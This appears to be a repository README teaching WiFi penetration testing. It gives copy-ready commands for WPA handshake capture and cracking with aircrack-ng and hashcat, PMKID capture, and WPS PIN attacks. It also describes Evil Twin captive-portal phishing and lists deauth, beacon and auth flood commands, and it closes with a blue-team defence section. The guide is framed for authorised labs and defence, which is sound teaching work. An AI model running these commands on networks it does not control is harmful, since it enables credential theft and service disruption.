# WiFi Hacking and Penetration Testing Guide

A **hands-on WiFi hacking and penetration testing guide**, written from my own lab notes. It walks the *full wireless workflow* the way I run it on an <mark>authorised engagement</mark>: **Recon**, **Monitor mode**, **Capturing a WPA/WPA2 handshake**, **Cracking it offline**, **WPS**, the **Evil twin**, and just as importantly *how a blue team detects and shuts all of this down*.

It shows how a ***real attacker actually attacks***, then replicates those same attacks in a <mark>lab you control</mark>, so you understand each one **hands-on** and *not just in theory*.

## How a Hacker cracks a WiFi password
<a id="overview"></a>

This is the most common attack on a home WiFi. It happens in five simple steps:

```mermaid
flowchart LR
    A[Scan the available<br/>WiFi networks] --> B[Pick one and<br/>listen to it]
    B --> C[Kick a connected<br/>device off for a second]
    C --> D[Capture the login<br/>as it reconnects]
    D --> E[Guess the password<br/>offline with a wordlist]
    E --> F[WiFi password<br/>cracked]
```

1. **Scan the networks.** The hacker scans all the available WiFi networks around them and picks the one they are allowed to test. They note its name and the channel it runs on.
2. **Listen to it.** They tune their adapter to that one network and start recording, waiting for a device to join.
3. **Kick a device off.** They send a small fake "disconnect" signal to a phone or laptop that is already connected. It drops for a second, then reconnects on its own.
4. **Capture the login.** That reconnect is the key moment. The device and the router swap a scrambled version of the password (called a "handshake"), and the hacker records it. This is not the password itself, just a locked version of it.
5. **Guess it offline.** Now away from the network, they run through a huge list of common passwords (`hashcat`) until one unlocks that handshake. Weak or common passwords fall fast. Long random ones usually survive.

The real password never travels through the air. The hacker only grabs the locked version and tries to crack it later, somewhere else. Company networks (WPA2-Enterprise) have no single shared password, so they need a different attack, covered later in this guide.

## Set up the lab: Linux and a packet-injection adapter
<a id="setup"></a>

Two things before any command.

**1. Boot a real Linux system, not VirtualBox.** Run **Kali** or **Parrot** as a dual boot or from a **live USB**, so the wireless card talks straight to the kernel. In VirtualBox or VMware you have to pass the USB adapter through, and monitor mode and injection are flaky or fail outright. A real boot is the reliable choice.

**2. Use an external adapter that supports packet injection.** Do not rely on your laptop's internal card: most (especially Intel) cannot inject, and tying up your only card is risky. An external USB adapter keeps your normal WiFi free and is the one piece of kit that actually matters. Monitor mode is a software mode and does **not** harm the adapter.

### Which adapter to buy

The chipset is everything. These have solid monitor mode and injection on Linux.

| Adapter | Chipset | Bands | Amazon | AliExpress |
| --- | --- | --- | --- | --- |
| **Alfa AWUS036NHA** (classic, rock-solid injection) | Atheros AR9271 | 2.4GHz | [Amazon](https://www.amazon.com/s?k=Alfa+AWUS036NHA) | [AliExpress](https://www.aliexpress.com/w/wholesale-alfa-awus036nha.html) |
| **Alfa AWUS036ACM** (best modern dual-band) | MediaTek MT7612U | 2.4 / 5GHz | [Amazon](https://www.amazon.com/s?k=Alfa+AWUS036ACM) | [AliExpress](https://www.aliexpress.com/w/wholesale-alfa-awus036acm.html) |
| **Alfa AWUS036ACH** (long range, dual-band) | RTL8812AU | 2.4 / 5GHz | [Amazon](https://www.amazon.com/s?k=Alfa+AWUS036ACH) | [AliExpress](https://www.aliexpress.com/w/wholesale-alfa-awus036ach.html) |
| **TP-Link TL-WN722N v1** (only v1) | Atheros AR9271 | 2.4GHz | [Amazon](https://www.amazon.com/s?k=TP-Link+TL-WN722N+v1) | [AliExpress](https://www.aliexpress.com/w/wholesale-tl-wn722n.html) |
| **TP-Link Archer T2U Plus** (budget, ~1000 INR) | RTL8821AU | 2.4 / 5GHz | [Amazon](https://www.amazon.com/s?k=TP-Link+Archer+T2U+Plus) | [AliExpress](https://www.aliexpress.com/w/wholesale-archer-t2u-plus.html) |

- **Alfa** adapters ship worldwide and are the most reliable; the **AWUS036ACM** is my top pick (dual-band, in-kernel driver, no out-of-tree mess).
- **TP-Link** is a cheaper way to learn on, but monitor mode is less reliable. For the **TL-WN722N get v1 only**: v2 and v3 use a Realtek chip that needs patched drivers.
- Avoid the TP-Link Archer T3U Plus (RTL8812BU): it needs an out-of-tree driver and injection is unreliable.

### Install the toolkit

Everything below uses the aircrack-ng suite and a few helpers. Install them, and optionally build the out-of-tree driver for your adapter, with the script in this repo:

```bash
sudo ./Documents/install.sh
```

That pulls `aircrack-ng`, `hashcat`, `hcxdumptool`, `hcxtools`, `wifite`, `reaver`, `bully`, `hostapd`, `dnsmasq`, `mdk4` and `macchanger`. Re-runnable and safe.

> From here on, every command runs against <mark>a router you own</mark> in your own lab. These are the exact steps a real attacker uses, which is why the only place you ever run them is on your own gear or an engagement you have in writing.

## Monitor mode and packet injection
<a id="monitor-mode"></a>

Your card normally listens only for frames addressed to **it** (managed mode). **Monitor mode** makes it hear *every* frame in the air, which is what recon and handshake capture need. **Injection** lets it *transmit* crafted frames, which is what the deauth and Evil Twin steps need.

Find your interface name first:

```bash
iw dev            # look for the wlanX name, e.g. wlan0
```

### How to turn on Monitor mode manually

No helper tool, just the kernel's own `iw` / `ip` stack:

```bash
sudo ip link set wlan0 down
sudo iw dev wlan0 set type monitor
sudo ip link set wlan0 up

iw dev wlan0 info          # confirm: it should say  type monitor
```

If the card keeps flipping back to managed mode, a background service (NetworkManager, wpa_supplicant) is fighting you for it. Clear them first:

```bash
sudo airmon-ng check kill  # stops the interfering processes
```

### How to turn on Monitor mode with airmon-ng

The aircrack-ng way, which handles the interfering processes and the mode switch in one step:

```bash
sudo airmon-ng check kill
sudo airmon-ng start wlan0

iw dev                     # the card is now in monitor mode (older builds name it wlan0mon)
```

To put the card back to normal when you are done:

```bash
sudo airmon-ng stop wlan0mon
sudo systemctl start NetworkManager
```

### How to check your adapter can do packet injection

Monitor mode lets you *listen*. Injection lets you *transmit*, and half the attacks here need it. Test it:

```bash
sudo aireplay-ng --test wlan0mon
```

Read the result:

- **`Injection is working!`** with nearby APs answering means you are set.
- **`0% success`** or silence means the driver does not inject, you are out of range, or you are parked on the wrong channel.

To test against one specific AP you own:

```bash
sudo aireplay-ng --test -e "YourLabSSID" -a AA:BB:CC:DD:EE:FF wlan0mon
```

## Recon: scan the air
<a id="recon"></a>

With the card in monitor mode, see what is around and pick your lab AP:

```bash
sudo airodump-ng wlan0mon
```

Note three things for your target from the output:

- **BSSID** the AP's MAC address
- **CH** the channel it runs on
- **ESSID** the network name

The bottom half lists **STATIONS**, the clients currently connected. You want an AP that has at least one client, because the client is what hands you the handshake.

## Method 1: Capture a WPA/WPA2 handshake and crack it offline
<a id="handshake"></a>

The classic attack, and the one in the overview at the top. You never break the encryption over the air; you record the handshake and guess the passphrase offline.

```mermaid
flowchart LR
    A[Lock onto the AP<br/>+ its channel] --> B[Record with airodump]
    B --> C[Deauth a client]
    C --> D[Client reconnects<br/>4-way handshake]
    D --> E[Handshake captured]
    E --> F[Crack offline<br/>hashcat / aircrack-ng]
```

### 1. Lock onto the target and record

Pin airodump to the AP's channel and write everything to disk:

```bash
sudo airodump-ng --bssid AA:BB:CC:DD:EE:FF --channel 6 --write lab-capture wlan0mon
```

Leave it running. When a client completes the handshake, **`WPA handshake: AA:BB:CC:DD:EE:FF`** appears top-right.

### 2. Deauth a client to force the handshake

A device only sends the handshake when it (re)joins. Rather than wait, knock one off so it reconnects. In a second terminal:

```bash
# -0 = deauth, 3 = a few bursts, -a = the AP, -c = the client
sudo aireplay-ng -0 3 -a AA:BB:CC:DD:EE:FF -c 11:22:33:44:55:66 wlan0mon
```

Use the **smallest count that works**. Watch the airodump window for the handshake line, then stop.

> On **WPA3**, or WPA2 with **802.11w (Protected Management Frames)** turned on, the deauth is rejected and this step simply fails. That is exactly what PMF is for (see [Blue team](#defence)).

### 3. Crack it offline

CPU, with aircrack-ng:

```bash
sudo aircrack-ng -w /usr/share/wordlists/rockyou.txt -b AA:BB:CC:DD:EE:FF lab-capture-01.cap
```

GPU, with hashcat (far faster): convert the capture, then run mode 22000:

```bash
hcxpcapngtool -o lab.hc22000 lab-capture-01.cap
hashcat -m 22000 lab.hc22000 /usr/share/wordlists/rockyou.txt
```

A weak or common passphrase falls quickly. A long random one does not, which is the whole defense.

### PMKID: the clientless shortcut

Some APs leak a **PMKID** in the first frame, so you can skip the deauth and the waiting entirely, no client needed:

```bash
sudo hcxdumptool -i wlan0mon -o lab.pcapng --enable_status=1
hcxpcapngtool -o lab.hc22000 lab.pcapng      # same mode 22000 as above
```

## WPS: the PIN shortcut
<a id="wps"></a>

If **WPS** is enabled, the 8-digit setup PIN is a far smaller space than the passphrase, and recovering the PIN hands you the passphrase. On a router you own with WPS on:

```bash
sudo reaver -i wlan0mon -b AA:BB:CC:DD:EE:FF -vv     # or: bully
```

Modern routers lock WPS after a few bad PINs, so this is slow or dead on current firmware, which is the point: **turn WPS off**.

## Method 2: Evil Twin and captive portal
<a id="evil-twin"></a>

Method 1 fails against a strong passphrase. The Evil Twin skips the crypto and targets the person instead.

```mermaid
flowchart LR
    A[Clone the AP<br/>same SSID] --> B[Deauth victims<br/>off the real AP]
    B --> C[Victims join<br/>the fake AP]
    C --> D[Captive portal asks<br/>for the WiFi password]
    D --> E[Victim types it in]
```

1. The attacker stands up a fake AP with the **same name** as the target, usually on a stronger signal.
2. They **deauth** clients off the real AP (same technique as above).
3. Devices reconnect to the look-alike.
4. The fake AP serves a **captive portal**: a convincing "router firmware update, re-enter your WiFi password" page.
5. The victim types the passphrase and the attacker reads it in plaintext. No cracking at all.

This is well-trodden, so use a tool built for it rather than wiring `hostapd` + `dnsmasq` by hand:

- **`wifite`** automates recon, handshake, PMKID and WPS in one run.
- **`airgeddon`** drives the whole Evil Twin + captive portal flow from a menu, good for learning because it narrates each step.

Run these **only** against your own lab SSID and your own test client.

## Knocking clients off: deauth and disruption
<a id="disruption"></a>

These are the frames that drop clients. They enable the attacks above, and on their own they are how "WiFi jammer" style disruption works. Shown for completeness and defense; **all of them are denial-of-service and belong only in a lab you own.** Every one is defeated by **802.11w (PMF)**.

| Technique | Standard command | What it does |
| --- | --- | --- |
| Targeted deauth | `aireplay-ng -0 5 -a <BSSID> -c <CLIENT> wlan0mon` | Drops one specific client. |
| Deauth flood | `aireplay-ng -0 0 -a <BSSID> wlan0mon` | Drops every client (`0` = continuous; use a finite count in a lab). |
| mdk4 deauth | `mdk4 wlan0mon d -b blacklist.txt` | Mass deauth / disassociation across a list. |
| Fake authentication | `aireplay-ng -1 0 -a <BSSID> wlan0mon` | Associates a fake client, used to keep a session alive for other attacks. |
| Beacon flood | `mdk4 wlan0mon b` | Floods the air with fake SSIDs, cluttering scans and confusing clients. |
| Auth flood | `mdk4 wlan0mon a -a <BSSID>` | Floods the AP with connection attempts to exhaust its client table. |

> There is **no legitimate reason** to run any of these against a network you do not control. In most countries it is a crime even without cracking anything.

## Corporate WiFi (WPA2-Enterprise)
<a id="enterprise"></a>

Company networks usually run **WPA2/WPA3-Enterprise (802.1X)**: no single shared password, each user authenticates to a **RADIUS** server. So handshake-cracking does not apply. The attack instead is a **rogue AP that impersonates the RADIUS endpoint** to capture the challenge/response (crackable with tools like `eaphammer` / `hostapd-wpe`), which works only when clients fail to validate the server certificate. The full, methodical version is in the checklists:

- [`checklists/wpa2-enterprise-assessment.md`](checklists/wpa2-enterprise-assessment.md)
- [`checklists/corporate-wifi-assessment.md`](checklists/corporate-wifi-assessment.md)

**Defense:** enforce server-certificate validation on every client (so a rogue RADIUS cannot impersonate the real one), and use EAP-TLS (client certificates) rather than password-based EAP where you can.

## Blue team: detect and shut it all down
<a id="defence"></a>

Every attack above has a defense, and they stack:

- **Long, random passphrase (15+ chars).** Offline cracking (Method 1) only beats guessable passwords; it cannot brute-force a strong one in any realistic time.
- **WPA3-SAE.** Resistant to the offline dictionary attack by design, so a captured handshake is not crackable the same way.
- **802.11w / Protected Management Frames.** Cryptographically protects deauth and disassoc frames, which defeats the deauth step, the Evil Twin's victim-moving step, and the whole disruption table at once. Mandatory in WPA3, optional in WPA2, turn it on.
- **Turn WPS off.** Removes the PIN shortcut entirely.
- **Teach users the one rule.** A real router **never** asks for the WiFi password through a web page after you are already connected. That prompt is always an attack, which is the only real defense against the Evil Twin.
- **WIDS / WIPS.** Wireless monitoring flags deauth floods, beacon floods and rogue APs so you see the attack while it happens.
- **Enterprise:** validate the RADIUS server certificate on every client; prefer EAP-TLS.

## Further reading

- aircrack-ng documentation: <https://www.aircrack-ng.org/documentation.html>
- hashcat mode 22000 (WPA-PBKDF2-PMKID+EAPOL): <https://hashcat.net/wiki/>
- The per-scenario [checklists](checklists/) in this repo for structured, reportable assessments.

